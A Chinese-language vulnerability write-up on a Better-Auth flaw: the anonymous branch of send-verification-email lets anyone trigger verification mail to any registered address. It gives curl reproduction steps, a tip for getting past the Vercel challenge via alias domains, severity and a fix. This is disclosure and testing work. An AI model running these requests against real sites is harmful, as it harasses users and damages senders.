# Better-Auth `send-verification-email` 匿名分支跳过邮箱归属校验

## 一句话结论

`POST /api/auth/send-verification-email` 的 handler 里，**邮箱归属比对只写在「有会话」分支**；`!session` 分支直接拿 `body.email` 调 `findUserByEmail()` 然后发信，不比对请求者身份。因此任何匿名者都能指定**任意已注册邮箱**（含管理员邮箱）无限次触发服务端签发验证邮件 → 邮件轰炸 / 受害者邮箱骚扰 / SMTP 配额与发信信誉消耗。

## 源码判据（如何自己确认根因，不依赖盲打）

从站点公开的前端 chunk 里能直接读到 handler 原文（Next.js 产物未混淆服务端分支）：

```js
let { email: t } = e.body, r = await r0(e);              // r0(e) = 取当前会话
if (!r) {                                                // ← 无会话分支：无任何归属校验
  let r = await e.context.internalAdapter.findUserByEmail(t);
  return r && await nW(e, r.user), e.json({ status: !0 });
}
if (r?.user.emailVerified)
  throw new X("BAD_REQUEST", { message: "You can only send a verification email to an unverified email" });
if (r?.user.email !== t)                                 // ← 归属比对只在这一支
  throw new X("BAD_REQUEST", { message: "You can only send a verification email to your own email" });
return await nW(e, r.user), e.json({ status: !0 });
```

`nW()` 内部用 `nM(context.secret, user.email)` 签 JWT，拼 `${baseURL}/verify-email?token=...&callbackURL=${body.callbackURL || "/"}` 交给 `sendVerificationEmail` —— 也就是 token 只投递到 `body.email` 对应的邮箱，攻击者拿不到，**不构成账号接管**。

找 chunk 的方法：

```bash
T=https://<静态别名域>
curl -sS -k --noproxy '*' "$T/" -o home.html
grep -oE '/_next/static/[A-Za-z0-9._~/-]+\.js' home.html | sort -u
# 逐个下载后检索（通常一个大 chunk 就够）
for u in $(grep -oE '/_next/static/[A-Za-z0-9._~/-]+\.js' home.html | sort -u); do
  curl -sS -k --noproxy '*' "$T$u" -o "chunk_$(basename $u)"
done
grep -l "send-verification-email\|You can only send a verification email" chunk_*.js
grep -o 'if(!r){[^}]*findUserByEmail[^}]*status:!0[^}]*}' chunk_*.js
```

判据：同时看到 `if(!r){ ... findUserByEmail(t) ... e.json({status:!0}) }` 与后面的 `if(r?.user.email!==t)throw`，即证明匿名分支无归属比对。

## 前置条件

- 目标为 Better-Auth 后端（`/api/auth/*`），且 `POST /api/auth/send-verification-email` 已挂载（`emailVerification.sendOnSignUp` 未关闭的常规部署都有）。
- 主判据（匿名 200）**零账号、零会话、零验证码 token**。
- 对照步需要任意一个自建有效会话：Cookie 名 `__Secure-better-auth.session_token`（https + secure 前缀）或 `better-auth.session_token`。
- 网络：必须 `curl --noproxy '*'` 直连。走平台/本机代理常出现 TLS 000 或响应被改写（本类目标最常见的假阴性来源）。
- 若主域 `/api/*` 返回 403 + `x-vercel-mitigated: challenge`（Vercel Security Checkpoint），换同一 deployment 的别名域（`static.<主域>` / `<project>.vercel.app`）即可，同路径行为一致。

## 复现步骤（核心是 200 vs 400 的确定性二分）

```bash
T=https://<目标域>
J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### A. 匿名打「他人已注册邮箱」（主判据）

```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "$T/api/auth/send-verification-email" \
  -H "$J" -H "Origin: $T" \
  --data '{"email":"admin@<主域>"}' \
  -w '\n[http %{http_code} %{size_download}]\n'
# 命中：HTTP 200，body {"status":true}，len=15
```

### B. 匿名打不存在邮箱（判断是否可作存在性 oracle）

```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "$T/api/auth/send-verification-email" \
  -H "$J" -H "Origin: $T" --data '{"email":"rnd'"$(date +%s)"'@example.org"}' -w '\n[%{http_code} %{size_download}]\n'
# 同形 200/15B = 不能当存在性 oracle（发信异常会被吞成 status:true）
```

### C. 重放（判无频控/无冷却/无验证码）

同一 body 连发 3 次、间隔 ≥3s。命中：3/3 均 200/15B。

### D. 带自建会话打同一请求（核心对照）

```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "$T/api/auth/send-verification-email" \
  -H "$J" -H "Origin: $T" \
  -b 'jar.txt' \
  --data '{"email":"admin@<主域>"}' -w '\n[%{http_code} %{size_download}]\n'
# 期望：HTTP 400，len≈146，{"code":"YOU_CAN_ONLY_SEND_A_VERIFICATION_EMAIL_TO_AN_UNVERIFIED_EMAIL",
#        "message":"You can only send a verification email to an unverified email"}
```

判读：**同一端点、同一 body，匿名 200 / 带会话 400** —— 校验逻辑只挂在有会话分支，匿名路径被完整跳过。

### E. 想看到真正的「归属」文案（重要陷阱）

上面 D 步可能先命中 `emailVerified` 状态门（因为自建账号 `emailVerified=true`）。要拿到 `You can only send a verification email to your own email`，必须用 **emailVerified=false** 的自建会话账号，再提交他人邮箱：

```bash
# 自建账号 emailVerified=false（注册后未点验证邮件即可），带该会话
# 提交 body.email = 另一个邮箱 → 期望 400 / message "You can only send a verification email to your own email"
```

两句话区别：`emailVerified` 门是「当前会话用户自己已验证 → 不给再发」；`own email` 门才是归属比对。**只看到前者不代表归属校验生效**，必须用未验证会话复现后者，或直接用源码判据。

## 影响与定级

- 可利用：匿名者以目标站名义对任意已注册用户（含 `admin@`）无限量发送验证邮件 → 受害者邮箱轰炸、服务端 SMTP 配额消耗、发信域名信誉受损。
- 不构成：账号接管（token 只到目标邮箱）、邮箱存在性枚举（响应同形同长）、开放重定向（`callbackURL` 另有白名单）。
- 定级：**low**（除非站点连 better-auth 自带 rateLimiter 都没有，可升 medium）。
- 修复口径：匿名分支不得按 `body.email` 发信，必须要求会话且 `session.user.email === body.email`；同时对全部发信动作统一限流 + 验证码，而不是只在有会话分支补归属校验。

## 与「端点未纳入 captcha 闸门」的区别（避免误判为重复）

这是同一端点的**另一条独立根因**：

- captcha 闸门漏挂：站点有 Turnstile 等闸门，但 `send-verification-email` 不在 `appliedFunctions` 覆盖内 → 修复是补闸门；
- 本条：handler 匿名分支本身没有归属校验 → **即使所有发信端点都纳入 captcha，此问题仍在**（攻击者过一次真验证码即可继续轰炸）。
- 两者可同时存在，应分开记录、分别修复。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 `{"code":"NOT_FOUND"}` | 该版本未挂载此路由，或 `emailVerification` 关闭；换版本/换站点 |
| 401 / 400「session required」 | 此部署强制登录后才允许发信（匿名分支不存在）；本条不成立 |
| 400 CAPTCHA verification failed / 403 | 发信端点已纳入验证码闸门；先过闸门再判断匿名分支 |
| 429 | 命中 better-auth 内置 rateLimiter；说明通道存在但被限速，不要持续压测 |
| HTTP 000 / TLS EOF / 响应体被改写 | 走了代理；改 `--noproxy '*'` 直连 |
| 403 + `x-vercel-mitigated: challenge` | 主域被 Vercel Security Checkpoint 质询；换同 deployment 别名域（`static.<主域>`、`<project>.vercel.app`） |
| 匿名 200 但怀疑是「边缘伪造」 | 用别名域或 `--resolve <域>:443:<源站IP>` 钉源站重放，仍 200 才算源站行为 |

## 取证纪律

- 优先用保留域邮箱（`example.org` / `example.invalid`）做基线；证明「对已注册他人邮箱成立」时用站点公开的 `admin@<主域>` 或自建第二账号，**重放 ≤3 次**，不做持续压测。
- 保留原始请求/响应与 chunk 文件（md5），报告里只写「任意已注册邮箱」能力，不夸大为账号接管。